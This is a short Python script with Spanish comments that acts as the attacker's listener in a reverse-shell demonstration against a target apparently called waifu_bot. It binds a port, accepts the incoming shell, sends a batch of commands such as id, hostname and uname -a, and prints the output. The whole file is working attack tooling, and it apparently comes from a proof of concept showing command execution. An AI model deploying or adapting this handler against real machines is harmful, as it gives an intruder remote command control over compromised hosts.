#!/usr/bin/env python3
"""
handler_waifu.py — listener del "atacante": recibe la reverse shell de
waifu_bot y ejecuta una bateria de comandos para demostrar la ejecucion.

Uso:
    ./handler_waifu.py --lport 9444 [--cmds 'id; hostname; uname -a']
"""
import argparse
import select
import socket
import sys
import time


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument('--lhost', default='0.0.0.0')
    ap.add_argument('--lport', type=int, default=9444)
    ap.add_argument('--cmds', default='id; hostname; uname -a; pwd')
    ap.add_argument('--quiet-wait', type=float, default=1.5,
                    help='segundos de silencio antes de dar la sesion por terminada')
    ap.add_argument('--max-wait', type=float, default=10.0)
    args = ap.parse_args()

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((args.lhost, args.lport))
    srv.listen(1)
    print(f'[*] handler escuchando en {args.lhost}:{args.lport} ...', flush=True)

    conn, addr = srv.accept()
    print(f'[*] reverse shell recibida de {addr[0]}:{addr[1]}', flush=True)
    conn.setblocking(False)

    cmds = args.cmds.split(';')
    t0 = time.time()
    last_data = time.time()
    banner = False
    while time.time() - t0 < args.max_wait:
        if not banner:
            for c in cmds:
                conn.sendall((c.strip() + '\n').encode())
                time.sleep(0.15)
            banner = True
        r, _, _ = select.select([conn], [], [], 0.25)
        if r:
            try:
                chunk = conn.recv(4096)
            except OSError:
                break
            if chunk:
                sys.stdout.write(chunk.decode(errors='replace'))
                sys.stdout.flush()
                last_data = time.time()
            else:
                break   # el victim cerro
        if banner and time.time() - last_data > args.quiet_wait:
            break

    print('\n[*] sesion terminada', flush=True)
    conn.close()
    srv.close()
    return 0


if __name__ == '__main__':
    sys.exit(main())